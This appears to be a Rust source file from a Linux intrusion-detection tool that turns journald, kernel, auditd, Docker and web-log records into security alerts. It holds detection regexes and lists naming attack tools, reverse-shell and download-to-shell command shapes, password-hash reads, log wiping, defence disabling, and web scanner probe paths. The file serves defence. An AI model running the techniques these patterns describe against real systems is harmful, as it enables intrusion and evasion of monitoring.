//! Detectors: raw records in, findings out. No I/O, so every rule is tested with sample lines. All
//! input here is attacker-controlled; this runs only in the unprivileged analyzer.

use std::collections::BTreeMap;
use std::sync::LazyLock;

use regex::Regex;

/// What a record means.
#[derive(Debug, Clone, PartialEq)]
pub enum Find {
    /// Email now (repeats merged, capped per day).
    Alert { cat: &'static str, text: String },
    /// Daily digest.
    Note { cat: &'static str, text: String },
    /// Near-certain break-in sign: alert now and the responder acts.
    High {
        kind: &'static str,
        pid: Option<u32>,
        /// Parent at detection time; evidence starts there if the suspect already exited.
        parent: Option<u32>,
        /// Exe the kernel reported (re-checked before ending a session).
        exe: String,
        text: String,
    },

    /// Failed SSH login (counts toward autoban).
    SshFail { ip: String },
    /// Firewall block (counts toward scan autoban).
    Blocked { ip: String, port: u16 },
    /// Successful SSH login; the analyzer decides if address/key are new.
    Login {
        user: String,
        ip: String,
        port: u16,
        method: String,
        fingerprint: String,
    },

    /// A command an AI agent ran: logged, and acted on when `verdict` says so.
    Agent {
        tool: String,
        /// The agent's own process (0: known only by its environment marker).
        agent_pid: u32,
        pid: Option<u32>,
        text: String,
        verdict: Option<super::agents::Verdict>,
        /// Command-text guesses (as for anyone else): noted, not emailed.
        guesses: bool,
    },

    /// First step of a two-step SSH login: the key, to name the login that follows.
    Partial {
        ip: String,
        port: u16,
        fingerprint: String,
    },
}

fn alert(cat: &'static str, text: impl Into<String>) -> Find {
    Find::Alert {
        cat,
        text: text.into(),
    }
}

fn note(cat: &'static str, text: impl Into<String>) -> Find {
    Find::Note {
        cat,
        text: text.into(),
    }
}

/// (identifier, message) from a journalctl JSON line. MESSAGE may be a byte array.
pub fn journal_fields(line: &str) -> Option<(String, String)> {
    let v: serde_json::Value = serde_json::from_str(line).ok()?;
    let id = v["SYSLOG_IDENTIFIER"].as_str().unwrap_or("").to_string();
    let msg = match &v["MESSAGE"] {
        serde_json::Value::String(s) => s.clone(),
        serde_json::Value::Array(b) => String::from_utf8_lossy(
            &b.iter()
                .filter_map(|x| x.as_u64().map(|n| n as u8))
                .collect::<Vec<_>>(),
        )
        .into_owned(),
        _ => return None,
    };
    // one line per alert: no control characters (a newline could fake a line)
    let msg = if msg.chars().any(char::is_control) {
        msg.chars()
            .flat_map(|c| {
                if c.is_control() {
                    c.escape_default().collect::<Vec<_>>()
                } else {
                    vec![c]
                }
            })
            .collect()
    } else {
        msg
    };
    Some((id, msg))
}

/// Journal entry with journald's trusted fields (_UID, _COMM), which the sender can't set.
#[derive(Debug, Clone, PartialEq)]
pub struct Entry {
    pub id: String,
    pub msg: String,
    pub uid: Option<u32>,
    pub comm: String,
}

pub fn journal_entry(line: &str) -> Option<Entry> {
    let v: serde_json::Value = serde_json::from_str(line).ok()?;
    let (id, msg) = journal_fields(line)?;
    Some(Entry {
        id,
        msg,
        uid: v["_UID"].as_str().and_then(|u| u.parse().ok()),
        comm: v["_COMM"].as_str().unwrap_or("").to_string(),
    })
}

/// Programs that log as root: sshd's monitor, logind, login, display managers, root-only account
/// tools. journald records the sender's real uid, so a line from these with another uid is forged.
const ROOT_IDS: [&str; 15] = [
    "systemd-journald",
    "auditd",
    "sshd",
    "sshd-session",
    "useradd",
    "userdel",
    "usermod",
    "groupadd",
    "groupdel",
    "chpasswd",
    "systemd-logind",
    "gdm-password",
    "lightdm",
    "sddm-helper",
    "login",
];
/// Setuid tools log with the caller's uid, so only the process name (`_COMM`) can be checked. It's
/// read from /proc on arrival and missing if the sender already exited.
const SETUID_IDS: [&str; 6] = ["sudo", "su", "passwd", "chage", "gpasswd", "pkexec"];

enum Source {
    Genuine,
    Unconfirmed,
    Forged,
}

fn source(e: &Entry) -> Source {
    if ROOT_IDS.contains(&e.id.as_str()) {
        return if e.uid == Some(0) {
            Source::Genuine
        } else {
            Source::Forged
        };
    }
    if SETUID_IDS.contains(&e.id.as_str()) {
        // journald keeps the first 15 characters of a process name
        return match e.comm.as_str() {
            "" => Source::Unconfirmed,
            c if c == e.id.chars().take(15).collect::<String>() => Source::Genuine,
            _ => Source::Forged,
        };
    }
    Source::Genuine
}

/// False only for a line that provably didn't come from the program it names.
pub fn believable(e: &Entry) -> bool {
    !matches!(source(e), Source::Forged)
}

/// sshd logs a user's logout from that user's own session process, so it's not root's.
static LOGOUT: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^Disconnected from user (\S+) (\S+) port \d+$").unwrap());

/// Judge a journal entry; lines claiming a program they didn't come from are reported as forged.
pub fn journal_checked(e: &Entry) -> Vec<Find> {
    if (e.id == "sshd" || e.id == "sshd-session")
        && let Some(c) = LOGOUT.captures(&e.msg)
    {
        return match c[2].parse::<std::net::IpAddr>() {
            Ok(ip) => vec![note(
                "login",
                format!("logout: {} from {}", &c[1], ip.to_canonical()),
            )],
            Err(_) => vec![],
        };
    }
    let finds = journal(&e.id, &e.msg);
    if finds.is_empty() {
        return finds;
    }
    match source(e) {
        Source::Genuine => finds,
        Source::Unconfirmed => finds
            .into_iter()
            .map(|f| match f {
                Find::Note { cat, text } => Find::Note {
                    cat,
                    text: format!("{text} (sender could not be confirmed)"),
                },
                Find::Alert { cat, text } => Find::Alert {
                    cat,
                    text: format!("{text} (sender could not be confirmed)"),
                },
                other => other,
            })
            .collect(),
        // its own kind with a daily cap: anyone can write such lines, so they don't get the
        // always-emailed treatment
        Source::Forged => vec![alert(
            "forgery",
            format!(
                "FORGED LOG LINE: {} ({}) wrote a line claiming to be from '{}': {}",
                e.uid
                    .map(|u| format!("uid {u}"))
                    .unwrap_or_else(|| "unknown uid".into()),
                if e.comm.is_empty() { "?" } else { &e.comm },
                e.id,
                e.msg.chars().take(300).collect::<String>()
            ),
        )],
    }
}

/// sshd puts the client address at the end; everything before it (user names, banners) is
/// client-chosen.
static ACCEPTED: LazyLock<Regex> = LazyLock::new(|| {
    // the user of a successful login is a real account, so the first "from <addr> port <n> ssh2" is
    // sshd's; what follows (key, certificate, hostbased names) is client-chosen
    Regex::new(r"^Accepted (\S+) for (.+?) from (\S+) port (\d+) ssh2(?:: (\S+) (SHA256:\S+)(?: .*)?|: .*)?$").unwrap()
});
static PARTIAL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^Partial publickey for .+? from (\S+) port (\d+) ssh2: \S+ (SHA256:\S+)(?: .*)?$")
        .unwrap()
});
static SSH_FAIL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"^(?:Failed \S+ for .* from (\S+) port \d+ ssh2|Invalid user .* from (\S+) port \d+|maximum authentication attempts exceeded for .* from (\S+) port \d+ ssh2 \[preauth\]|(?:Connection closed|Disconnected) by (?:authenticating|invalid) user .* (\S+) port \d+ \[preauth\])$",
    )
    .unwrap()
});

/// A name that is no account here: (name, address). Lazy name, anchored end, so the address is
/// sshd's last one; the name is client-chosen and only ever compared whole.
static INVALID_USER: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^(?:Invalid user|Failed \S+ for invalid user|Connection closed by invalid user|Disconnected (?:by|from) invalid user) (.*?) (?:from )?(\S+) port \d+(?: ssh2)?(?: \[preauth\])?$").unwrap()
});

/// The address that tried the decoy login name over SSH. Only from a genuine sshd line: a forged
/// one must not get someone else banned.
pub fn decoy_login(e: &Entry, name: &str) -> Option<String> {
    if name.is_empty()
        || !(e.id == "sshd" || e.id == "sshd-session")
        || !matches!(source(e), Source::Genuine)
    {
        return None;
    }
    let c = INVALID_USER.captures(&e.msg)?;
    if &c[1] != name {
        return None;
    }
    c[2].parse::<std::net::IpAddr>()
        .ok()
        .map(|ip| ip.to_canonical().to_string())
}

pub fn journal(id: &str, m: &str) -> Vec<Find> {
    let sshd = id == "sshd" || id == "sshd-session";
    if sshd && let Some(c) = ACCEPTED.captures(m) {
        let Ok(ip) = c[3].parse::<std::net::IpAddr>() else {
            return vec![];
        };
        return vec![Find::Login {
            user: c[2].to_string(),
            ip: ip.to_canonical().to_string(),
            port: c[4].parse().unwrap_or(0),
            method: c[1].to_string(),
            fingerprint: c.get(6).map(|f| f.as_str().to_string()).unwrap_or_default(),
        }];
    }
    if sshd && let Some(c) = PARTIAL.captures(m) {
        let Ok(ip) = c[1].parse::<std::net::IpAddr>() else {
            return vec![];
        };
        return vec![Find::Partial {
            ip: ip.to_canonical().to_string(),
            port: c[2].parse().unwrap_or(0),
            fingerprint: c[3].to_string(),
        }];
    }
    if sshd && let Some(c) = SSH_FAIL.captures(m) {
        let ip = (1..=4)
            .find_map(|i| c.get(i))
            .and_then(|g| g.as_str().parse::<std::net::IpAddr>().ok());
        return ip
            .map(|ip| {
                vec![Find::SshFail {
                    ip: ip.to_canonical().to_string(),
                }]
            })
            .unwrap_or_default();
    }
    if sshd {
        return vec![];
    }
    match id {
        // failures first: their lines contain COMMAND= too
        "sudo"
            if m.contains("incorrect password")
                || m.contains("NOT in sudoers")
                || m.contains("command not allowed")
                || m.contains("not allowed to") =>
        {
            vec![alert("sudo", format!("failed sudo: {m}"))]
        }
        "sudo" if m.contains("COMMAND=") => {
            let user = m.split(" :").next().unwrap_or("?").trim();
            let as_ = m
                .split("USER=")
                .nth(1)
                .and_then(|r| r.split([' ', ';']).next())
                .unwrap_or("?");
            vec![note(
                "sudo",
                format!(
                    "{user} (as {as_}): {}",
                    m.split("COMMAND=").nth(1).unwrap_or("")
                ),
            )]
        }
        "su" if m.contains("FAILED") => vec![alert("account", format!("failed su: {m}"))],
        "su" if m.contains("session opened") => vec![note("sudo", format!("su: {m}"))],
        "pkexec" => vec![note("sudo", format!("pkexec: {m}"))],
        "gdm-password" | "lightdm" | "sddm-helper" | "login" if m.contains("session opened") => {
            vec![note(
                "login",
                format!(
                    "at the machine: {}",
                    m.split("session opened for ").nth(1).unwrap_or(m)
                ),
            )]
        }
        "gdm-password" | "lightdm" | "sddm-helper" | "login"
            if m.contains("authentication failure") || m.contains("FAILED") =>
        {
            vec![alert("login", format!("failed login at the machine: {m}"))]
        }
        // journald rate-limited lines; if they were sshd's, logins may have been missed
        "systemd-journald" if m.starts_with("Suppressed") => {
            if m.contains("ssh") {
                vec![alert(
                    "system",
                    format!(
                        "the journal dropped SSH log lines (rate limit), so logins may have been missed: {m}"
                    ),
                )]
            } else {
                vec![note("system", m)]
            }
        }
        // a full disk (or one an attacker filled) suspends auditd: no commands, credential or decoy
        // reads are seen until it resumes
        "auditd" => {
            let l = m.to_ascii_lowercase();
            if [
                "suspend",
                "no space left",
                "low on disk space",
                "disk error",
            ]
            .iter()
            .any(|w| l.contains(w))
            {
                vec![alert(
                    "system",
                    format!(
                        "THE AUDIT SYSTEM STOPPED RECORDING (commands, credential and decoy reads go unseen until it resumes; free disk space, then: sudo auditctl --signal resume): {m}"
                    ),
                )]
            } else if l.contains("resum") {
                vec![note("system", m)]
            } else {
                vec![]
            }
        }
        "systemd-logind" if m.starts_with("System is") || m.starts_with("Power key") => {
            vec![note("system", m)]
        }
        "useradd" | "userdel" | "usermod" | "groupadd" | "groupdel" | "gpasswd" | "passwd"
        | "chpasswd" | "chage" => {
            vec![alert("account", format!("{id}: {m}"))]
        }
        _ => vec![],
    }
}

/// Kernel lines. `usb` carries the last "New USB device" across lines.
pub fn kernel(m: &str, usb: &mut String, usb_alerts: bool) -> Vec<Find> {
    if m.contains("[UFW BLOCK]") {
        let get = |k: &str| {
            m.split_whitespace()
                .find_map(|w| w.strip_prefix(k))
                .map(String::from)
        };
        // only new inbound TCP attempts: outbound blocks carry our own address, and anything but a
        // bare SYN isn't a scan
        let incoming = get("IN=").is_some_and(|i| !i.is_empty()) && m.contains(" OUT= ");
        let syn = m.contains("PROTO=TCP")
            && m.split_whitespace().any(|w| w == "SYN")
            && !m.split_whitespace().any(|w| w == "ACK");
        if !(incoming && syn) {
            return vec![];
        }
        return match (
            get("SRC=").and_then(|ip| ip.parse::<std::net::IpAddr>().ok()),
            get("DPT=").and_then(|p| p.parse().ok()),
        ) {
            (Some(ip), Some(port)) => vec![Find::Blocked {
                ip: ip.to_canonical().to_string(),
                port,
            }],
            _ => vec![],
        };
    }
    if m.contains("module verification failed") || m.contains("taints kernel") {
        return vec![alert(
            "kernel",
            format!("unsigned or out-of-tree kernel module: {m}"),
        )];
    }
    if m.contains("Out of memory") || m.contains("Killed process") {
        return vec![note("resource", format!("kernel: {m}"))];
    }
    if m.contains("New USB device found") {
        *usb = m
            .split("idVendor=")
            .nth(1)
            .map(|v| format!("idVendor={v}"))
            .unwrap_or_default();
        return vec![];
    }
    if !usb_alerts {
        return vec![];
    }
    if let Some(p) = m.split("Product: ").nth(1) {
        return vec![note("usb", format!("USB device plugged in: {p} ({usb})"))];
    }
    if m.contains("usb-storage") || m.contains("removable disk") {
        return vec![alert("usb", format!("USB STORAGE plugged in: {m} ({usb})"))];
    }
    vec![]
}

pub fn package(line: &str) -> Vec<Find> {
    let w: Vec<&str> = line.split_whitespace().collect();
    if w.len() >= 4 && ["install", "upgrade", "remove", "purge"].contains(&w[2]) {
        let to = w.get(5).map(|t| format!(" -> {t}")).unwrap_or_default();
        return vec![note(
            "package",
            format!(
                "{} {} {}{to}",
                w[2],
                w[3],
                w.get(4).copied().unwrap_or("").replace("<none>", "")
            ),
        )];
    }
    for key in [
        "Installed: ",
        "Upgraded: ",
        "Erased: ",
        "] installed ",
        "] upgraded ",
        "] removed ",
    ] {
        if let Some(rest) = line.split(key).nth(1) {
            return vec![note(
                "package",
                format!("{} {rest}", key.trim_matches([']', ' ', ':'])),
            )];
        }
    }
    vec![]
}

pub fn docker(line: &str) -> Vec<Find> {
    let v: serde_json::Value = serde_json::from_str(line).unwrap_or_default();
    let (ty, action) = (
        v["Type"].as_str().unwrap_or(""),
        v["Action"].as_str().unwrap_or(""),
    );
    let attrs = &v["Actor"]["Attributes"];
    match (ty, action) {
        ("container", "create" | "start" | "die" | "destroy") => {
            vec![note(
                "container",
                format!(
                    "{action}: {} ({})",
                    attrs["name"].as_str().unwrap_or("?"),
                    attrs["image"].as_str().unwrap_or("?")
                ),
            )]
        }
        ("image", "pull" | "delete") => vec![note(
            "container",
            format!("image {action}: {}", attrs["name"].as_str().unwrap_or("?")),
        )],
        _ => vec![],
    }
}

/// Paths no site here serves that scanners try everywhere. No WordPress paths: on a WordPress site
/// that would ban real visitors.
static PROBE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)^/(?:\.env|\.git/|\.aws/|\.ssh/|phpmyadmin|pma/|cgi-bin/|vendor/phpunit|boaform|HNAP1|actuator|server-status|shell\?)|\.\./\.\./|/etc/passwd|\$\{jndi:").unwrap()
});
static COMMON_LOG: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"^(\S+) \S+ \S+ \[[^\]]*\] "[A-Z]+ (\S+)[^"]*" (\d{3}) "#).unwrap()
});

/// Attack probe in an access log: client address, judged only on the path (not Referer or
/// User-Agent) and only on a 4xx response.
pub fn web_probe(line: &str) -> Option<String> {
    let (ip, path, status) = if let Ok(v) = serde_json::from_str::<serde_json::Value>(line) {
        // Caddy JSON logs
        let r = &v["request"];
        let ip = [&r["client_ip"], &r["remote_ip"]]
            .iter()
            .find_map(|x| x.as_str())?
            .to_string();
        (
            ip,
            r["uri"].as_str()?.to_string(),
            v["status"].as_u64()? as u16,
        )
    } else {
        let c = COMMON_LOG.captures(line)?;
        (c[1].to_string(), c[2].to_string(), c[3].parse().ok()?)
    };
    if !(400..500).contains(&status) || !PROBE.is_match(&path) {
        return None;
    }
    ip.parse::<std::net::IpAddr>()
        .ok()
        .map(|a| a.to_canonical().to_string())
}

// ---------- commands from the audit log ----------

const TOOLS: &str = r"mimikatz|pypykatz|lazagne|linpeas|linenum|lse\.sh|linux-exploit-suggester|les\.sh|pspy|unix-privesc-check|chisel|ligolo|frpc|frps|ngrok|gs-netcat|gsocket|tsh|revsocks|iox|rpivot|sshuttle|msfconsole|msfvenom|meterpreter|sliver|sliver-server|empire|havoc|cobaltstrike|beacon|sqlmap|hydra|medusa|ncrack|john|hashcat|unshadow|crackmapexec|netexec|nxc|kerbrute|rubeus|bloodhound|responder|secretsdump(?:\.py)?|psexec\.py|wmiexec\.py|smbexec\.py|atexec\.py|dcomexec\.py|getuserspns\.py|impacket-\S+|nmap|masscan|zmap|rustscan|naabu|nuclei|nikto|gobuster|ffuf|dirb|dirsearch|wpscan|hping3|slowloris|xerxes|xmrig|xmr-stak|minerd|cpuminer|nbminer|lolminer|t-rex|kinsing|kdevtmpfsi|watchbog|ethminer|phoenixminer|proxychains4?|torsocks|tor|ettercap|bettercap|arpspoof|dsniff|mitmproxy|aircrack-ng|weevely|socat|ncat|nc|netcat|nc\.traditional|nc\.openbsd|insmod|rmmod|diamorphine|reptile|beurk|setenforce|chattr";
static TOOL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(&format!(r"(?i)(?:^|/)(?:{TOOLS})$")).unwrap());
const NETCAT: [&str; 6] = [
    "socat",
    "ncat",
    "nc",
    "netcat",
    "nc.traditional",
    "nc.openbsd",
];
static NETCAT_BAD: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(\s-[a-z]*[ec]\b|exec:|system:|listen|\s-l\b|/bin/(ba)?sh)").unwrap()
});
/// Programs that read every file in a directory (search, archive, copy), at their packaged paths
/// only.
const FOLDER_WALKERS: [&str; 18] = [
    "grep", "egrep", "fgrep", "zgrep", "rg", "ag", "ack", "tar", "bsdtar", "cpio", "cp", "rsync",
    "zip", "7z", "7za", "7zz", "rclone", "find",
];

fn walks_folders(exe: &str) -> bool {
    ["/usr/bin/", "/bin/", "/usr/sbin/", "/sbin/"]
        .iter()
        .filter_map(|d| exe.strip_prefix(d))
        .any(|name| FOLDER_WALKERS.contains(&name))
}

const HIGH_TOOLS: [&str; 18] = [
    "mimikatz",
    "pypykatz",
    "lazagne",
    "xmrig",
    "xmr-stak",
    "minerd",
    "cpuminer",
    "nbminer",
    "lolminer",
    "t-rex",
    "kinsing",
    "kdevtmpfsi",
    "watchbog",
    "ethminer",
    "phoenixminer",
    "diamorphine",
    "reptile",
    "meterpreter",
];

/// Inside a container these concern the container's own files and accounts: still alerts, but
/// rate-limited.
const CONTAINER_LOCAL: [&str; 4] = [
    "new admin account",
    "reading password hashes",
    "setuid bit",
    // entrypoint scripts often run as www-data
    SERVICE_SHELL,
];

/// Rules about one program, matched only against the program that actually ran (see `ran_as`).
const PROGRAM_RULES: [&str; 8] = [
    "erasing login records",
    "wiping logs",
    "turning off a defence",
    "new admin account",
    "setuid bit",
    "container with access to the host",
    "breaking out to the host",
    "reading password hashes",
];

/// Names for the program that ran, each followed by its args: the kernel-reported exe
/// (unforgeable), argv[0] (multi-call binaries like xtables-nft-multi act on it), and for
/// interpreters the script (ufw is Python).
fn ran_as(exe: &str, args: &[String]) -> Vec<String> {
    let base = |p: &str| p.rsplit('/').next().unwrap_or(p).to_string();
    let rest = |from: usize| args.get(from..).map(|a| a.join(" ")).unwrap_or_default();
    let mut out = vec![format!("{} {}", base(exe), rest(1))];
    if let Some(a0) = args.first() {
        out.push(format!("{} {}", base(a0), rest(1)));
    }
    // the interpreter's name, maybe with a version (python3.12); not just a prefix (sha256sum)
    let b = base(exe);
    let interp = ["python", "perl", "ruby", "sh", "bash", "dash", "node"]
        .iter()
        .any(|i| {
            b.strip_prefix(i)
                .is_some_and(|v| v.chars().all(|c| c.is_ascii_digit() || c == '.'))
        });
    if interp && let Some(script) = args.get(1).filter(|a| !a.starts_with('-')) {
        out.push(format!("{} {}", base(script), rest(2)));
    }
    out
}

/// Rarely normal admin work: always emailed (category "attack") so noisy commands can't bury them.
fn serious(why: &str) -> bool {
    why.starts_with("attack tool")
        || [
            "reverse shell",
            "scripted reverse shell",
            "erasing login records",
            "wiping logs",
            "hiding shell history",
            "turning off a defence",
            "breaking out to the host",
            "reading password hashes",
            "crypto miner",
            "new admin account",
            "writing a login or root file by hand",
            "library injection",
            "malicious cron",
            SERVICE_SHELL,
        ]
        .contains(&why)
}

const SERVICE_SHELL: &str = "shell started by a web or database service";
const SHELLS: [&str; 7] = ["sh", "bash", "dash", "zsh", "ksh", "mksh", "ash"];
/// PHP's mail(): `sh -c "<sendmail_path> [-f<sender>]"`. Exact, one sender token of address
/// characters only: anything more (sendmail's -X writes files) is not mail.
static PHP_MAIL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^/usr/(?:s?bin|lib)/sendmail -t -i(?: -f'?[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+'?)?$")
        .unwrap()
});

fn php_mail(args: &[String]) -> bool {
    args.len() == 3 && args[1] == "-c" && PHP_MAIL.is_match(&args[2])
}

/// Only rotated or archived logs (sysstat sa files, logrotate .N/.gz copies), no live log.
static ROTATED_LOG: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^\S*\b(?:rm|shred)\b(?:\s+-\S+)*(?:\s+/var/log/\S*(?:/sar?\d+|\.\d+|\.\d+\.gz|\.gz|\.xz|\.zst|\.bz2|\.old))+\s*$")
        .unwrap()
});

/// Shell redirects that empty a log: matched on the whole command text.
static REDIRECTS: LazyLock<Vec<(Regex, &'static str)>> = LazyLock::new(|| {
    [
        (
            r">\s*/var/log/(?:wtmp|btmp|lastlog)\b",
            "erasing login records",
        ),
        (r">\s*/var/log/(?:auth|syslog)", "wiping logs"),
    ]
    .iter()
    .map(|(r, w)| (Regex::new(r).unwrap(), *w))
    .collect()
});

static PATTERNS: LazyLock<Vec<(Regex, &'static str, bool)>> = LazyLock::new(|| {
    [
        (r"/dev/(?:tcp|udp)/[^/\s]+", "network socket from a shell", false),
        // the shell's own -i (in its options, so `sh -c 'env -i ...'` doesn't count), then a stream
        // redirect (`>& /dev/tcp/...`, `0>&1`, `<&3`); plain `> file` or `2>/dev/null` doesn't
        // count
        (r#"(?:^|[\s/;|&(`"'])(?:bash|sh|zsh|dash)(?:\s+-[a-zA-Z]+)*\s+-[a-zA-Z]*i[a-zA-Z]*(?:\s|$).*(?:[0-9]?[<>]&|&>|>\s*/dev/(?:tcp|udp)/)"#, "interactive shell redirect", false),
        (r"\bpty\.spawn\b|socket\.socket\(.*connect|subprocess.*\bsocket\b|IO::Socket|fsockopen|TCPSocket\.new", "scripted reverse shell", true),
        (r"\b(?:curl|wget)\b[^|;]*\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b", "download piped into a shell", false),
        (r"\bbase64\s+(?:-d|--decode)[^|;]*\|\s*(?:ba|z|da)?sh\b|\becho\s+[A-Za-z0-9+/=]{60,}\s*\|", "hidden encoded command", false),
        (r"\b(?:python3?|perl|ruby|php)\s+-[a-z]*[ce]\b.*(?:exec|eval|system|base64|socket)", "one-line script runner", false),
        (r"\bchmod\s+(?:[ugo]*\+s|[0-7]?[4-7][0-7]{3})\b", "setuid bit", false),
        (r"\b(?:history\s+-c|unset\s+HISTFILE|HISTFILE=/dev/null|HISTSIZE=0)", "hiding shell history", false),
        // the program that ran (a long sha256sum or tar list that names /var/log doesn't count);
        // shell redirects into these files are in REDIRECTS
        (r"(?:shred|truncate|rm)\b.*/var/log/(?:wtmp|btmp|lastlog)\b", "erasing login records", true),
        (r"(?:shred|truncate|rm)\b.*\s/var/log/|journalctl\s+--vacuum", "wiping logs", false),
        // whole firewall or built-in chain flushed (not ufw's own ufw-* chains), ufw disabled (also
        // --force), auditing off, or a guard service stopped (not pahara's undo timers)
        (r"\b(?:ufw\s+(?:--force\s+)?disable|ip6?tables(?:\s+-[tw]\s*\S*)*\s+-F(?:\s*$|\s+(?:INPUT|OUTPUT|FORWARD)\b|\s+-)|nft\s+flush\s+ruleset|auditctl\s+(?:-e\s*0|-D)|systemctl\s+(?:stop|disable|mask)\s+(?:ufw|fail2ban|auditd|tailscaled|pahara-(?:collector|analyzer|responder|audit)))", "turning off a defence", false),
        (r"\bdocker\s+run\b.*(?:--privileged|-v\s*/:|--volume[= ]/:|--pid[= ]host|--net(?:work)?[= ]host.*--cap-add)", "container with access to the host", false),
        (r"\bnsenter\b.*-t\s*1\b", "breaking out to the host", false),
        (r"\b(?:cat|less|more|head|tail|cp|scp|base64|xxd)\s+.*/etc/(?:shadow|gshadow)\b", "reading password hashes", false),
        (r"/proc/\d+/(?:mem|maps)|\bgcore\b|\bgdb\s+-p\b", "reading another program's memory", false),
        (r"stratum\+(?:tcp|ssl)://|--donate-level|\bpool\.(?:minexmr|supportxmr|hashvault)", "crypto miner", true),
        (r"\b(?:useradd|adduser|usermod)\b.*(?:-o\b|-u\s*0\b|-G\s*\S*(?:sudo|root|docker))", "new admin account", false),
        (r"(?:echo|printf|tee|cat)\b.*>>?\s*\S*(?:authorized_keys|/etc/sudoers|/etc/passwd|ld\.so\.preload)", "writing a login or root file by hand", false),
        (r"\bLD_PRELOAD=", "library injection", false),
        (r"\bcrontab\s+-[a-z]*\s*.*(?:curl|wget|/dev/tcp|base64)", "malicious cron", false),
        (r"\.onion\b", "Tor address", false),
    ]
    .into_iter()
    .map(|(p, why, high)| (Regex::new(&format!("(?i){p}")).unwrap(), why, high))
    .collect()
});
static LOCAL_SOCKET: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"/dev/(?:tcp|udp)/(?:localhost|127\.|0\.0\.0\.0|::1|\[::1\])").unwrap()
});
static EID: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"msg=audit\([\d.]+:(\d+)\)").unwrap());
static ARG: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"\ba(\d+)(?:\[\d+\])?=("[^"]*"|\S+)"#).unwrap());
static KV: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"\b(auid|uid|euid|exe|cwd|pid|parent|key|comm|success|tty|ses|arch|syscall|a1|a2|pahara_ctr|pahara_agent_pid|pahara_agent_cwd|pahara_agent)=("[^"]*"|\S+)"#,
    )
    .unwrap()
});

fn decode(v: &str) -> String {
    if let Some(s) = v.strip_prefix('"') {
        return s.trim_end_matches('"').to_string();
    }
    if v.len().is_multiple_of(2) && v.bytes().all(|b| b.is_ascii_hexdigit()) {
        let bytes: Vec<u8> = (0..v.len())
            .step_by(2)
            .filter_map(|i| u8::from_str_radix(&v[i..i + 2], 16).ok())
            .collect();
        // decoded text is user-chosen: escape control characters
        return String::from_utf8_lossy(&bytes)
            .replace('\0', " ")
            .chars()
            .flat_map(|c| {
                if c.is_control() {
                    c.escape_default().collect::<Vec<_>>()
                } else {
                    vec![c]
                }
            })
            .collect();
    }
    v.to_string()
}

/// The audit system's name for this machine's own system calls.
#[cfg(target_arch = "x86_64")]
const NATIVE_ARCH: &str = "c000003e";
#[cfg(target_arch = "aarch64")]
const NATIVE_ARCH: &str = "c00000b7";

/// True for a call that can only return names or labels, never a file's contents. The audit system
/// logs these as reads too: opening a folder to list it (with O_DIRECTORY the kernel refuses
/// anything but a folder), and the link and label lookups of `ls -l`. The kernel reports the call
/// and its flags, so a program can't fake them; anything else, or unknown, counts as a read.
fn names_only(ev: &BTreeMap<&'static str, String>) -> bool {
    if ev.get("arch").map(String::as_str) != Some(NATIVE_ARCH) {
        return false;
    }
    let lists_folder = |flags: &str| {
        ev.get(flags)
            .and_then(|v| u64::from_str_radix(v, 16).ok())
            // the kernel uses the low 32 bits
            .is_some_and(|f| f as u32 & libc::O_DIRECTORY as u32 != 0)
    };
    match ev.get("syscall").and_then(|s| s.parse::<i64>().ok()) {
        Some(libc::SYS_openat) => lists_folder("a2"),
        #[cfg(target_arch = "x86_64")]
        Some(libc::SYS_open) => lists_folder("a1"),
        #[cfg(target_arch = "x86_64")]
        Some(libc::SYS_readlink) => true,
        Some(
            libc::SYS_readlinkat
            | libc::SYS_getxattr
            | libc::SYS_lgetxattr
            | libc::SYS_fgetxattr
            | libc::SYS_listxattr
            | libc::SYS_llistxattr
            | libc::SYS_flistxattr,
        ) => true,
        _ => false,
    }
}

/// Groups auditd records by event id and judges each finished event.
#[derive(Default)]
pub struct ExecWatch {
    cur: Option<String>,
    ev: BTreeMap<&'static str, String>,
    args: BTreeMap<usize, String>,
    /// audit key -> decoy path
    pub decoys: BTreeMap<String, String>,
    /// audit key -> decoy owner uid (0 for system decoys)
    pub decoy_owner: BTreeMap<String, u32>,
    /// programs allowed to read decoys (noted, never acted on)
    pub decoy_ignore: Vec<String>,
    /// pahara's own exe
    pub self_exe: Option<String>,
    /// uid -> name
    pub users: BTreeMap<u32, String>,
    /// container short id -> name, from Docker events
    pub containers: BTreeMap<String, String>,
    /// Every home folder (an agent started in one gets a narrowed workspace).
    pub homes: Vec<String>,
    /// Owner accounts, and whether this is a workstation (owners' own terminal work is quieter).
    pub owners: Vec<String>,
    pub workstation: bool,
    /// Audit sessions from logins that weren't an owner's key: never quieter.
    pub untrusted_ses: std::collections::BTreeSet<String>,
    /// Accounts that only run agents -> their home (the workspace).
    pub agent_users: BTreeMap<String, String>,
    /// audit key -> watched credential or startup file in a home folder, re-read from
    /// `home_map` when an unknown key shows up (at most once a minute)
    pub home_files: BTreeMap<String, String>,
    pub home_map: Option<std::path::PathBuf>,
    pub home_map_read: Option<std::time::Instant>,
    /// Programs allowed to read credential files (full paths), besides each file's own tools.
    pub credential_readers: Vec<String>,
    /// Web and database service accounts (`alerts.service_users`).
    pub service_users: Vec<String>,
}

impl ExecWatch {
    /// " inside container NAME" for a tagged record, else "".
    pub fn inside(&self, id: Option<&String>) -> String {
        match id.filter(|i| !i.is_empty()) {
            Some(i) => format!(
                " inside container {}",
                self.containers.get(i).cloned().unwrap_or_else(|| i.clone())
            ),
            None => String::new(),
        }
    }
}

impl ExecWatch {
    pub fn feed(&mut self, line: &str) -> Vec<Find> {
        // auditd with name_format prefixes lines with "node=<host> "
        let line = match line.strip_prefix("node=") {
            Some(rest) => rest.split_once(' ').map_or(line, |(_, l)| l),
            None => line,
        };
